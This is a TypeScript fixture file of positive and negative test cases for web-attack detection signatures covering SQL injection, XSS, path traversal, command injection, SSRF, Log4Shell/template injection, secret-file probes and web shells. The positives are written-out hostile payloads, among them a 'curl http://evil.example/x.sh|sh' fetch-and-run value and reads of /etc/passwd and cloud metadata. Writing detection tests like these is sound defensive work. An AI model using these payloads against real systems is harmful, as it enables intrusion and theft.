/**
 * Positive and negative fixtures for every signature rule (SPEC §9.5). Each
 * negative is something real visitors or real sites do.
 */
import type { DetectionEvent } from "../../src/rules/types.ts";
import { ev, req } from "./events.ts";

export interface Fixture {
  label: string;
  event: DetectionEvent;
}

const f = (label: string, event: DetectionEvent): Fixture => ({ label, event });

export const SIGNATURE_FIXTURES: Record<string, { positive: Fixture[]; negative: Fixture[] }> = {
  "WEB-001": {
    positive: [
      f("tautology", req("/products", "id=1' OR '1'='1")),
      f("encoded union", req("/item", "id=1%27%20UNION%20SELECT%20NULL,NULL--")),
      f("double-encoded tautology", req("/p", "id=1%2527%2520or%25201%253D1")),
      f("comment-split union", req("/p", "q=1 UNION/**/SELECT/**/version()")),
      f("time-based", req("/p", "id=1' AND SLEEP(5)--")),
      f("stacked drop", req("/p", "q=1;DROP TABLE users")),
      f("quote and comment", req("/login", "user=admin'--")),
      f("error-based", req("/p", "id=extractvalue(1,concat(0x7e,version()))")),
      f("in the path", req("/item/1'%20or%201=1--")),
      f("number tautology without quotes", req("/item", "id=1 OR 1=1")),
      f("sqlmap boolean probe", req("/item", "id=1) AND 4567=4567 AND (1234=1234")),
      f("column counting", req("/item", "id=1 ORDER BY 7-- -")),
      f("in a search box called keyword", req("/search", "keyword=' UNION SELECT null,null--")),
    ],
    negative: [
      f("search with SQL words", req("/search", "q=select+a+union+for+workers")),
      f("numbers and words", req("/search", "q=rooms for 2 or 3 guests and 1 dog")),
      f("shop sort order", req("/shop", "q=order by 5 december")),
      f("blog about SQL", req("/blog/sql-union-select-tutorial")),
      f("apostrophe in a name", req("/search", "q=O'Reilly+books")),
      f("apostrophe then or", req("/search", "name=D'Angelo or something")),
      f("sleep as a word", req("/search", "q=sleep+apnea+treatment")),
      f("drop table tennis", req("/search", "q=drop table tennis lessons")),
      f("hashtag", req("/search", "q=#hashtag")),
      f("sorting", req("/shop", "sort=price&order=desc")),
      f("possessive", req("/s", "comment=Tom's and Jerry's = classic")),
    ],
  },
  "WEB-002": {
    positive: [
      f("script tag", req("/search", "q=<script>alert(1)</script>")),
      f("encoded event handler", req("/s", "q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E")),
      f("entity-encoded svg", req("/s", "q=&lt;svg onload=alert(1)&gt;")),
      f("javascript url", req("/go", "next=javascript:alert(document.cookie)")),
      f("unicode-escaped script", req("/s", "q=\\u003cscript\\u003e")),
      f("iframe javascript src", req("/s", "q=<iframe src=javascript:alert(1)>")),
      f("body onload", req("/s", "q=<body onload=prompt(1)>")),
    ],
    negative: [
      f("bold tag question", req("/search", "q=how to use the <b> tag")),
      f("javascript blog", req("/blog/javascript-tutorial")),
      f("book title", req("/search", "q=javascript: the good parts")),
      f("maths", req("/search", "q=a < b and c > d")),
      f("error handling", req("/search", "q=onerror handling in python")),
      f("cookie policy", req("/search", "q=document cookie policy")),
    ],
  },
  "WEB-003": {
    positive: [
      f("classic passwd", req("/download", "file=../../../../etc/passwd")),
      f("encoded slashes", req("/page", "p=..%2f..%2f..%2fetc%2fpasswd")),
      f("double-encoded win.ini", req("/f", "f=%252e%252e%252f%252e%252e%252fwin.ini")),
      f("php filter", req("/index.php", "p=php://filter/convert.base64-encode/resource=index.php")),
      f("absolute passwd", req("/view", "f=/etc/passwd")),
      f("backslashes", req("/f", "path=..\\..\\windows\\win.ini")),
      f("overlong utf-8 dots", req("/f", "file=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd")),
    ],
    negative: [
      f("one level up", req("/images/../logo.png")),
      f("words", req("/search", "q=etc and passwords")),
      f("relative link", req("/r", "url=https://example.com/a/../b")),
      f("file url to a page", req("/r", "u=file:///Users/me/doc.pdf")),
    ],
  },
  "WEB-004": {
    positive: [
      f("semicolon cat", req("/ping", "ip=127.0.0.1;cat /etc/passwd")),
      f("pipe id", req("/lookup", "host=x|id")),
      f("subshell", req("/s", "q=$(whoami)")),
      f("backticks", req("/s", "cmd=`id`")),
      f("newline id", req("/ping", "ip=8.8.8.8%0aid")),
      f("or whoami", req("/s", "x=a||whoami")),
      f("bin bash", req("/s", "c=;/bin/bash -i")),
      f("sleep", req("/s", "h=;sleep 5")),
      f("curl pipe sh", req("/s", "u=;curl http://evil.example/x.sh|sh")),
    ],
    negative: [
      f("pets", req("/search", "q=dog & cat")),
      f("rock and roll", req("/search", "q=rock & roll")),
      f("recipe", req("/search", "q=salt; pepper")),
      f("passport id", req("/search", "q=passport & id")),
      f("ls brand", req("/search", "q=ls")),
      f("cat food", req("/search", "q=fish & chips; cat food")),
      f("shell docs", req("/search", "q=/bin/bash shebang")),
    ],
  },
  "WEB-005": {
    positive: [
      f("cloud metadata", req("/fetch", "url=http://169.254.169.254/latest/meta-data/")),
      f("gopher redis", req("/f", "u=gopher://127.0.0.1:6379/_")),
      f("localhost admin", req("/r", "next=http://localhost/admin")),
      f("ipv6 loopback", req("/img", "src=http://[::1]/")),
      f("private range", req("/f", "u=http://10.0.0.5/")),
      f("google metadata", req("/f", "u=http://metadata.google.internal/computeMetadata/v1/")),
    ],
    negative: [
      f("public image", req("/f", "url=https://example.com/img.png")),
      f("router help", req("/search", "q=192.168 router setup")),
      f("internal redirect", req("/r", "next=/dashboard")),
      f("localhost tutorial", req("/search", "q=localhost tutorial")),
    ],
  },
  "WEB-006": {
    positive: [
      f("log4shell", req("/", "x=${jndi:ldap://x.example/a}")),
      f("obfuscated jndi", req("/", "x=${${lower:j}ndi:ldap://x}")),
      f("jinja maths", req("/hello", "name={{7*7}}")),
      f("erb", req("/", "q=<%= 7*7 %>")),
      f("python class walk", req("/", "t={{''.__class__.__mro__}}")),
      f("jndi split", req("/", "q=${::-j}${::-n}di")),
      f(
        "spring4shell",
        req("/", "class.module.classLoader.resources.context.parent.pipeline.first.pattern=x"),
      ),
    ],
    negative: [
      f("mustache docs", req("/search", "q={{name}}")),
      f("price template", req("/", "msg=${price}")),
      f("maths", req("/search", "q=7*7")),
      f("ruby string", req("/search", "q=hello #{world}")),
    ],
  },
  "WEB-007": {
    positive: [
      f(".env probe", req("/.env", "", { status: 404 })),
      f("exposed .git", req("/.git/config", "", { status: 200 })),
      f("config backup", req("/wp-config.php.bak", "", { status: 404 })),
      f("database dump", req("/backup.sql", "", { status: 403 })),
      f("aws credentials", req("/.aws/credentials", "", { status: 404 })),
      f("phpinfo", req("/phpinfo.php", "", { status: 404 })),
      f("nested .env", req("/api/.env", "", { status: 404 })),
    ],
    negative: [
      f("dotenv blog", req("/blog/dotenv-guide")),
      f("security.txt", req("/.well-known/security.txt")),
      f("environment page", req("/environment")),
      f("env.html", req("/env.html")),
      f("info page", req("/info")),
      f("javascript", req("/static/app.js")),
    ],
  },
  "WEB-009": {
    positive: [f("sqlmap", ev({ ua: "sqlmap/1.8#stable", bot: "scanner" }))],
    negative: [f("browser", ev())],
  },
  "WEB-011": {
    positive: [
      f("phpunit eval-stdin", req("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php")),
      f("apache traversal", req("/cgi-bin/.%2e/.%2e/.%2e/bin/sh")),
      f("laravel ignition", req("/_ignition/execute-solution")),
      f("spring actuator env", req("/actuator/env")),
      f("thinkphp", req("/index.php", "s=/Index/\\think\\app/invokefunction")),
    ],
    negative: [
      f("bare actuator", req("/actuator")),
      f("normal cgi", req("/cgi-bin/test.cgi")),
      f("bootstrap css", req("/vendor/bootstrap.css")),
      f("a page called script", req("/script")),
      f("plugin readme", req("/wp-content/plugins/akismet/readme.txt")),
    ],
  },
  "WEB-013": {
    positive: [f("trace", ev({ method: "TRACE" })), f("propfind", ev({ method: "PROPFIND" }))],
    negative: [
      f("get", ev({ method: "GET" })),
      f("post", ev({ method: "POST" })),
      f("put", ev({ method: "PUT" })),
    ],
  },
  "WEB-014": {
    positive: [
      f("php in uploads", req("/wp-content/uploads/2026/10/x.php", "", { status: 200 })),
      f("php5 in uploads", req("/uploads/a.php5", "", { status: 200 })),
      f("known shell", req("/c99.php", "", { status: 200 })),
      f("POST to a script among images", req("/images/x.php", "", { status: 200, method: "POST" })),
      f("command sent to a cached script", req("/cache/a.php", "cmd=id", { status: 200 })),
    ],
    negative: [
      f("image resizer", req("/images/thumb.php", "src=a.jpg&w=200", { status: 200 })),
      f("minifier", req("/assets/min.php", "f=app.js", { status: 200 })),
      f("shell not found", req("/wp-content/uploads/2026/10/x.php", "", { status: 404 })),
      f("image", req("/wp-content/uploads/photo.jpg", "", { status: 200 })),
      f("front controller", req("/index.php", "", { status: 200 })),
      f("article", req("/shell-script-guide", "", { status: 200 })),
    ],
  },
  "BOT-002": {
    positive: [
      f("fake googlebot", ev({ bot: "fake_bot", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)" })),
    ],
    negative: [
      f(
        "real googlebot",
        ev({ bot: "search_engine", ua: "Mozilla/5.0 (compatible; Googlebot/2.1)" }),
      ),
    ],
  },
  "AUTH-007": {
    positive: [
      f(
        "tor login",
        ev({ type: "auth.login.success", tor: true, identifierHint: "j***@g***.com" }),
      ),
      f("hosting login", ev({ type: "auth.login.success", hosting: true })),
    ],
    negative: [
      f("home login", ev({ type: "auth.login.success" })),
      f("failed tor login", ev({ type: "auth.login.failure", tor: true })),
    ],
  },
  "AUTH-009": {
    positive: [
      f("made administrator", ev({ type: "account.role_changed", reason: "administrator" })),
      f("made owner", ev({ type: "account.role_changed", reason: "Owner" })),
    ],
    negative: [f("made editor", ev({ type: "account.role_changed", reason: "editor" }))],
  },
  "ADMIN-001": {
    positive: [
      f("plugin activated", ev({ type: "admin.action", reason: "plugin activated: hello-dolly" })),
    ],
    negative: [f("post published", ev({ type: "admin.action", reason: "post published" }))],
  },
};
